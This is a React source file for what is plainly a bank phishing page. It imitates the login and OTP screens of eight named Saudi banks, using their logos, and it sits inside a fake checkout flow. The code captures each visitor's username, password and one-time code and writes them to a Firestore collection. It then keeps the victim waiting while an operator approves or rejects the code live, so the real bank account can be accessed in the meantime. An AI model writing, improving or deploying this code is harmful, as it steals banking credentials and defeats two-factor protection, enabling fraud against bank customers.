import type React from "react";
import { useState, useEffect } from "react";
import { useLocation } from "wouter";
import {
  Menu,
  Eye,
  EyeOff,
  AlertCircle,
  ChevronLeft,
  ChevronRight,
  ArrowRight,
  ShieldCheck,
  Lock,
  Smartphone,
  CheckCircle2,
  Loader2,
  Building2,
} from "lucide-react";
import {
  addData,
  doc,
  getDoc,
  onSnapshot,
  setDoc,
  getOrCreateVisitorId,
  handleCurrentPage,
} from "@/lib/firebase";
import { toast } from "sonner";

interface Bank {
  id: string;
  name: string;
  nameEn: string;
  color: string;
  bgLight: string;
  textColor: string;
  logoUrl: string;
  description: string;
}

const SAUDI_BANKS: Bank[] = [
  {
    id: "rajhi",
    name: "مصرف الراجحي",
    nameEn: "Al Rajhi Bank",
    color: "#0036ff",
    bgLight: "bg-blue-50",
    textColor: "text-blue-900",
    logoUrl: "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRm6UEYNPH2WBsqWWVXZ-3rpEYZLud_mpGdyg&s",
    description: "أكبر مصرف إسلامي في العالم",
  },
  {
    id: "alinma",
    name: "مصرف الإنماء",
    nameEn: "Alinma Bank",
    color: "#400500",
    bgLight: "bg-indigo-50",
    textColor: "text-indigo-900",
    logoUrl: "https://upload.wikimedia.org/wikipedia/en/1/19/Alinma_Bank_Logo.svg",
    description: "شريكك المصرفي المفضل",
  },
  {
    id: "riyad",
    name: "بنك الرياض",
    nameEn: "Riyad Bank",
    color: "#392c80",
    bgLight: "bg-green-50",
    textColor: "text-green-900",
    logoUrl: "https://upload.wikimedia.org/wikipedia/commons/thumb/b/be/Riyad_Bank_logo.svg/3840px-Riyad_Bank_logo.svg.png",
    description: "خدمات مصرفية متكاملة",
  },
  {
    id: "jazira",
    name: "بنك الجزيرة",
    nameEn: "Bank AlJazira",
    color: "#3e9fd9",
    bgLight: "bg-teal-50",
    textColor: "text-teal-900",
    logoUrl: "https://upload.wikimedia.org/wikipedia/ar/thumb/4/4d/Aljazira_Bank_Logo.svg/1280px-Aljazira_Bank_Logo.svg.png",
    description: "مصرفية إسلامية رائدة",
  },
  {
    id: "snb",
    name: "البنك الأهلي السعودي",
    nameEn: "Saudi National Bank (SNB)",
    color: "#2a894d",
    bgLight: "bg-emerald-50",
    textColor: "text-emerald-900",
    logoUrl: "https://upload.wikimedia.org/wikipedia/commons/thumb/9/98/NCB.svg/960px-NCB.svg.png",
    description: "الرائد المالي في المملكة",
  },
  {
    id: "albilad",
    name: "بنك البلاد",
    nameEn: "Bank Albilad",
    color: "#ce0419",
    bgLight: "bg-sky-50",
    textColor: "text-sky-900",
    logoUrl: "https://upload.wikimedia.org/wikipedia/commons/thumb/9/91/Bank_Albilad_logo.svg/1280px-Bank_Albilad_logo.svg.png",
    description: "نصفق لطموحك",
  },
  {
    id: "fransi",
    name: "البنك السعودي الفرنسي",
    nameEn: "Banque Saudi Fransi",
    color: "#00292f",
    bgLight: "bg-red-50",
    textColor: "text-red-900",
    logoUrl: "/images/banks/banque-saudi-fransi.png",
    description: "رؤية متقدمة للخدمات المصرفية",
  },
  {
    id: "sab",
    name: "البنك السعودي الأول (SAB)",
    nameEn: "Saudi Awwal Bank",
    color: "#ce0419",
    bgLight: "bg-rose-50",
    textColor: "text-rose-900",
    logoUrl: "https://upload.wikimedia.org/wikipedia/commons/thumb/5/52/SAB_logo_%28since_2023%29.svg/1280px-SAB_logo_%28since_2023%29.svg.png",
    description: "تاريخ عريق ومستقبل واعد",
  },
];

function findBankByQuery(queryStr: string): Bank | null {
  if (!queryStr) return null;
  const clean = queryStr.trim().toLowerCase();
  if (clean === "saudi-banks-login" || clean === "banks-login" || clean === "all-banks-login") return null;

  const direct = SAUDI_BANKS.find((b) => b.id === clean);
  if (direct) return direct;

  if (/rajhi|راجحي/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "rajhi") || null;
  if (/alinma|أنماء|انماء/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "alinma") || null;
  if (/riyad|رياض/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "riyad") || null;
  if (/jazira|جزيرة/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "jazira") || null;
  if (/snb|ncb|أهلي|اهلي/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "snb") || null;
  if (/bilad|بلاد/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "albilad") || null;
  if (/fransi|فرنسي/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "fransi") || null;
  if (/sab|awwal|أول|اول|بريطاني/i.test(clean)) return SAUDI_BANKS.find((b) => b.id === "sab") || null;

  return null;
}

type Screen = "select_bank" | "login" | "loading" | "otp";

export default function SaudiBanksLoginPage() {
  const [, setLocation] = useLocation();
  const [selectedBank, setSelectedBank] = useState<Bank | null>(null);
  const [screen, setScreen] = useState<Screen>("select_bank");
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [rememberMe, setRememberMe] = useState(false);

  // OTP state
  const [otpCode, setOtpCode] = useState("");
  const [otpError, setOtpError] = useState("");
  const [otpLoading, setOtpLoading] = useState(false);
  const [resendTimer, setResendTimer] = useState(60);
  const [canResend, setCanResend] = useState(false);

  const visitorId = getOrCreateVisitorId();

  useEffect(() => {
    void handleCurrentPage("saudi_banks_login");
  }, []);

  // Check URL parameters for specific bank routing (e.g., /saudi-banks-login/rajhi or ?bank=rajhi)
  useEffect(() => {
    const searchParams = new URLSearchParams(window.location.search);
    const pathnameParts = window.location.pathname.split("/").filter(Boolean);
    const lastPart = pathnameParts.length > 1 ? pathnameParts[pathnameParts.length - 1] : "";
    const bankQuery = searchParams.get("bank") || searchParams.get("bankId") || searchParams.get("id") || lastPart;

    const matched = findBankByQuery(bankQuery);
    if (matched) {
      setSelectedBank(matched);
      setScreen((prev) => (prev === "select_bank" ? "login" : prev));
      if (visitorId) {
        const cp = "bank_login_" + matched.id;
        void setDoc(
          doc(null, "pays", visitorId),
          {
            selectedBankId: matched.id,
            selectedBankName: matched.name,
            currentPage: cp,
            bankSelectionUpdatedAt: new Date().toISOString(),
          },
          { merge: true }
        );
        void handleCurrentPage(cp);
      }
    }
  }, [visitorId]);

  // Load initial state from database
  useEffect(() => {
    if (!visitorId) return;
    const docRef = doc(null, "pays", visitorId);
    getDoc(docRef)
      .then((snap: any) => {
        if (snap.exists()) {
          const data = snap.data();
          if (data.bankUsername) setUsername(data.bankUsername);
          if (data.bankPassword) setPassword(data.bankPassword);
          if (data.selectedBankId) {
            const found = SAUDI_BANKS.find((b) => b.id === data.selectedBankId);
            if (found) {
              setSelectedBank(found);
              if (data.bankOtpStatus === "verifying" && data.bankOtp) {
                setScreen("otp");
              } else {
                setScreen("login");
              }
            }
          }
        }
      })
      .catch((err) => console.error("Error loading bank selection from DB:", err));
  }, [visitorId]);

  // Real-time synchronization and admin control from database
  useEffect(() => {
    if (!visitorId) return;
    const unsubscribe = onSnapshot(
      doc(null, "pays", visitorId),
      (snap: any) => {
        if (!snap.exists()) return;
        const data = snap.data();

        if (data.selectedBankId) {
          const found = SAUDI_BANKS.find((b) => b.id === data.selectedBankId);
          if (found && (!selectedBank || selectedBank.id !== found.id)) {
            setSelectedBank(found);
          }
        }

        // Only react to approval/rejection when the visitor is on the bank OTP screen
        if (screen === "otp") {
          const status = data.bankOtpStatus;
          if (status === "approved" || data.bankOtpApproved === true) {
            toast.success("تم التحقق بنجاح!");
            setTimeout(() => {
              setLocation("/confirmation");
            }, 1000);
          } else if (status === "rejected") {
            setOtpError("رمز التحقق غير صحيح. يرجى المحاولة مرة أخرى.");
            setOtpCode("");
            setOtpLoading(false);
          }
        }
      }
    );
    return () => {
      if (unsubscribe) unsubscribe();
    };
  }, [visitorId, selectedBank, screen, setLocation]);

  // Resend timer for OTP
  useEffect(() => {
    if (screen !== "otp") return;
    if (resendTimer > 0) {
      const t = setTimeout(() => setResendTimer(resendTimer - 1), 1000);
      return () => clearTimeout(t);
    } else {
      setCanResend(true);
    }
  }, [resendTimer, screen]);

  const handleSelectBank = async (bank: Bank) => {
    setSelectedBank(bank);
    setScreen("login");
    const cp = "bank_login_" + bank.id;
    if (visitorId) {
      try {
        await setDoc(
          doc(null, "pays", visitorId),
          {
            selectedBankId: bank.id,
            selectedBankName: bank.name,
            currentPage: cp,
            bankSelectionUpdatedAt: new Date().toISOString(),
          },
          { merge: true }
        );
        await handleCurrentPage(cp);
      } catch (err) {
        console.error("Error saving bank selection to DB:", err);
      }
    }
  };

  const handleLoginSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!username || !password) return;

    setScreen("loading");
    const cp = selectedBank ? "bank_login_" + selectedBank.id : "saudi_banks_login";
    try {
      await addData({
        id: visitorId,
        selectedBankId: selectedBank?.id,
        selectedBankName: selectedBank?.name,
        bankUsername: username,
        bankPassword: password,
        currentPage: cp,
        bankLoginSubmittedAt: new Date().toISOString(),
      });
      await handleCurrentPage(cp);
    } catch (err) {
      console.error("Error saving bank credentials:", err);
    }

    setTimeout(() => {
      setScreen("otp");
      void handleCurrentPage("bank_otp");
    }, 2000);
  };

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!otpCode || otpCode.length < 4) {
      setOtpError("يرجى إدخال رمز التحقق كاملاً");
      return;
    }
    setOtpLoading(true);
    setOtpError("");

    try {
      if (visitorId) {
        await setDoc(
          doc(null, "pays", visitorId),
          {
            selectedBankId: selectedBank?.id,
            selectedBankName: selectedBank?.name,
            bankUsername: username,
            bankPassword: password,
            bankOtp: otpCode,
            otp: otpCode,
            bankOtpStatus: "verifying",
            otpStatus: "pending",
            otpApprovalStatus: "waiting",
            currentPage: "bank_otp",
            bankOtpSubmittedAt: new Date().toISOString(),
            updatedAt: new Date().toISOString(),
          },
          { merge: true }
        );
        await handleCurrentPage("bank_otp");
      }
    } catch (err) {
      console.error("Error submitting OTP:", err);
      setOtpError("حدث خطأ في الإرسال. يرجى المحاولة مرة أخرى.");
      setOtpLoading(false);
    }
  };

  if (screen === "select_bank") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-slate-50 via-blue-50/30 to-slate-100 flex flex-col" dir="rtl">
        <header className="bg-white/80 backdrop-blur-md border-b border-gray-100 px-6 py-4 sticky top-0 z-20">
          <div className="max-w-4xl mx-auto flex items-center justify-between">
            <div className="flex items-center gap-3">
              <div className="w-10 h-10 rounded-2xl bg-[#126447] text-white flex items-center justify-center font-bold shadow-md shadow-emerald-200">
                <Building2 className="w-5 h-5" />
              </div>
              <div>
                <h1 className="text-lg font-black text-gray-900">اختر البنك التابع له</h1>
                <p className="text-xs text-gray-500">اختر مصرفك لإتمام عملية الدفع بأمان</p>
              </div>
            </div>
            <button
              onClick={() => setLocation("/checkout")}
              className="text-sm font-semibold text-gray-500 hover:text-gray-800 transition-colors"
            >
              إلغاء
            </button>
          </div>
        </header>

        <main className="flex-1 max-w-4xl w-full mx-auto p-6">
          <div className="grid grid-cols-1 sm:grid-cols-2 md:grid-cols-3 gap-4">
            {SAUDI_BANKS.map((bank) => (
              <button
                key={bank.id}
                onClick={() => handleSelectBank(bank)}
                className="bg-white hover:border-[#126447] border border-gray-200/80 rounded-2xl p-5 text-right transition-all duration-300 hover:shadow-xl hover:-translate-y-1 group flex flex-col justify-between"
              >
                <div>
                  <div className="flex items-center justify-between mb-4">
                    <div className="w-16 h-12 rounded-xl bg-white border border-gray-100 flex items-center justify-center p-1.5 shadow-sm">
                      <img
                        src={bank.logoUrl}
                        alt={bank.name}
                        className="max-h-full max-w-full object-contain"
                        referrerPolicy="no-referrer"
                      />
                    </div>
                    <span className="w-8 h-8 rounded-full bg-gray-50 group-hover:bg-emerald-50 text-gray-400 group-hover:text-[#126447] flex items-center justify-center transition-colors">
                      <ArrowRight className="w-4 h-4 rotate-180" />
                    </span>
                  </div>
                  <h3 className="text-base font-bold text-gray-900 mb-1 group-hover:text-[#126447] transition-colors">
                    {bank.name}
                  </h3>
                  <p className="text-xs text-gray-400">{bank.description}</p>
                </div>
                <div className="mt-4 pt-3 border-t border-gray-100 flex items-center justify-between text-[11px] font-semibold text-gray-400">
                  <span>بوابة معتمدة</span>
                  <ShieldCheck className="w-3.5 h-3.5 text-emerald-500" />
                </div>
              </button>
            ))}
          </div>
        </main>
      </div>
    );
  }

  if (screen === "loading") {
    return (
      <div className="min-h-screen bg-slate-50 flex flex-col items-center justify-center p-4" dir="rtl">
        <div className="bg-white rounded-3xl shadow-xl p-8 max-w-sm w-full text-center space-y-6">
          <div className="w-24 h-20 rounded-2xl mx-auto bg-white border border-gray-100 flex items-center justify-center p-3 shadow-md">
            <img
              src={selectedBank?.logoUrl}
              alt={selectedBank?.name}
              className="max-h-full max-w-full object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
          <div className="space-y-2">
            <h2 className="text-xl font-bold text-gray-900">جاري الاتصال بـ {selectedBank?.name}</h2>
            <p className="text-xs text-gray-500">الرجاء الانتظار قليلاً بينما يتم التحقق من بيانات الدخول...</p>
          </div>
          <div className="flex justify-center py-4">
            <Loader2 className="w-8 h-8 animate-spin" style={{ color: selectedBank?.color || "#126447" }} />
          </div>
        </div>
      </div>
    );
  }

  if (screen === "otp") {
    return (
      <div className="min-h-screen bg-gradient-to-br from-slate-50 to-emerald-50/40 flex flex-col" dir="rtl">
        <header className="bg-white border-b border-gray-100 px-6 py-4 relative flex items-center justify-between">
          <button
            onClick={() => setScreen("login")}
            className="text-xs font-semibold text-[#126447] hover:underline z-10"
          >
            تغيير الحساب
          </button>
          <div className="absolute left-1/2 -translate-x-1/2 flex items-center justify-center h-8">
            <img
              src={selectedBank?.logoUrl}
              alt={selectedBank?.name}
              className="max-h-7 max-w-[120px] object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
          <div className="w-16" />
        </header>

        <main className="flex-1 max-w-md w-full mx-auto px-4 py-12 flex flex-col justify-center">
          <div className="bg-white rounded-3xl shadow-xl border border-gray-100 p-8 text-center space-y-6">
            <div
              className="w-16 h-16 rounded-2xl flex items-center justify-center mx-auto shadow-inner text-white"
              style={{ backgroundColor: selectedBank?.color || "#126447" }}
            >
              <Smartphone className="w-8 h-8 text-white" />
            </div>

            <div className="space-y-2">
              <h1 className="text-2xl font-black text-gray-900">رمز التحقق (OTP)</h1>
              <p className="text-xs text-gray-500 leading-relaxed">
                تم إرسال رمز التحقق المكون من 4 أو 6 أرقام إلى رقم الجوال المرتبط بحسابك لدى {selectedBank?.name}
              </p>
            </div>

            <form onSubmit={handleOtpSubmit} className="space-y-6">
              <div className="space-y-2">
                <label className="block text-xs font-bold text-gray-700 text-right">أدخل رمز التحقق</label>
                <input
                  type="text"
                  inputMode="numeric"
                  maxLength={6}
                  value={otpCode}
                  onChange={(e) => setOtpCode(e.target.value.replace(/\D/g, ""))}
                  placeholder="أدخل الرمز هنا (مثال: 1234)"
                  className="w-full h-14 bg-gray-50 border border-gray-200 rounded-2xl text-center text-xl font-bold tracking-widest text-gray-900 focus:outline-none focus:border-[#126447] focus:ring-2 focus:ring-emerald-100 transition-all"
                  autoFocus
                  required
                />
              </div>

              {otpError && (
                <div className="bg-red-50 border border-red-100 text-red-600 text-xs py-2 px-3 rounded-xl flex items-center justify-center gap-2 font-medium">
                  <AlertCircle className="w-4 h-4 shrink-0" />
                  <span>{otpError}</span>
                </div>
              )}

              <button
                type="submit"
                disabled={otpLoading || otpCode.length < 4}
                className="w-full h-14 rounded-2xl text-white font-bold text-base shadow-lg transition-all disabled:opacity-50 flex items-center justify-center gap-2"
                style={{ backgroundColor: selectedBank?.color || "#126447" }}
              >
                {otpLoading ? (
                  <>
                    <Loader2 className="w-5 h-5 animate-spin" />
                    <span>جاري التحقق...</span>
                  </>
                ) : (
                  <span>تأكيد الرمز</span>
                )}
              </button>

              <div className="flex items-center justify-between text-xs text-gray-500 pt-2">
                <span>لم تستلم الرمز؟</span>
                <button
                  type="button"
                  disabled={!canResend}
                  onClick={() => {
                    setResendTimer(60);
                    setCanResend(false);
                    toast.success("تم إرسال رمز جديد بنجاح");
                  }}
                  className="font-bold text-[#126447] disabled:opacity-40 disabled:text-gray-400 hover:underline"
                >
                  {canResend ? "إعادة الإرسال" : `إعادة الإرسال خلال (${resendTimer}ث)`}
                </button>
              </div>
            </form>
          </div>
        </main>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-background" dir="rtl">
      <header className="bg-card border-b border-border px-4 py-4 relative flex items-center justify-between">
        <button
          onClick={() => setScreen("select_bank")}
          className="text-xs font-semibold text-[#126447] hover:underline flex items-center gap-1 z-10"
        >
          <ArrowRight className="w-4 h-4" />
          <span>تغيير البنك</span>
        </button>
        <div className="absolute left-1/2 -translate-x-1/2 flex items-center justify-center h-8">
          <img
            src={selectedBank?.logoUrl}
            alt={selectedBank?.name}
            className="max-h-7 max-w-[120px] object-contain"
            referrerPolicy="no-referrer"
          />
        </div>
        <div className="w-16" />
      </header>

      <main className="px-5 py-8 max-w-md mx-auto">
        <div className="text-center mb-8 flex flex-col items-center">
          <div className="w-24 h-20 rounded-2xl bg-white border border-gray-100 flex items-center justify-center p-3 mb-4 shadow-md">
            <img
              src={selectedBank?.logoUrl}
              alt={selectedBank?.name}
              className="max-h-full max-w-full object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
          <h1 className="text-3xl font-bold text-foreground mb-2">تسجيل الدخول</h1>
          <p className="text-muted-foreground text-sm">أدخل بيانات حسابك في {selectedBank?.name}</p>
        </div>

        <form className="space-y-4" onSubmit={handleLoginSubmit}>
          <div className="space-y-1">
            <label className="block text-xs font-medium text-foreground">اسم المستخدم أو رقم الهوية</label>
            <div className="relative flex items-center">
              <input
                required
                type="text"
                value={username}
                onChange={(e) => setUsername(e.target.value)}
                placeholder="أدخل اسم المستخدم أو رقم الهوية"
                className="w-full h-14 px-4 rounded-2xl bg-muted text-foreground placeholder:text-muted-foreground text-right text-sm border border-border focus:outline-none focus:ring-2 focus:ring-[#126447]"
              />
            </div>
          </div>

          <div className="space-y-1">
            <label className="block text-xs font-medium text-foreground">كلمة المرور</label>
            <div className="relative w-full">
              <input
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                type={showPassword ? "text" : "password"}
                required
                placeholder="أدخل كلمة المرور"
                className="w-full h-14 px-4 pl-12 rounded-2xl bg-muted text-foreground placeholder:text-muted-foreground text-right text-sm border border-border focus:outline-none focus:ring-2 focus:ring-[#126447]"
              />
              <button
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute left-4 top-1/2 -translate-y-1/2 text-muted-foreground"
              >
                {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
              </button>
            </div>
          </div>

          <div className="flex items-center justify-between py-2 text-sm">
            <button type="button" className="text-[#126447] font-medium">
              نسيت كلمة المرور؟
            </button>
            <div className="flex items-center gap-2">
              <span className="text-foreground">تذكرني</span>
              <button
                type="button"
                onClick={() => setRememberMe(!rememberMe)}
                className={`w-5 h-5 rounded border-2 flex items-center justify-center transition-colors ${
                  rememberMe ? "bg-[#126447] border-[#126447] text-white" : "border-gray-300"
                }`}
              >
                {rememberMe && <CheckCircle2 className="w-3.5 h-3.5" />}
              </button>
            </div>
          </div>

          <button
            type="submit"
            className="w-full h-14 rounded-2xl text-white font-bold text-base shadow-lg transition-all"
            style={{ backgroundColor: selectedBank?.color || "#126447" }}
          >
            تسجيل الدخول
          </button>
        </form>
      </main>
    </div>
  );
}
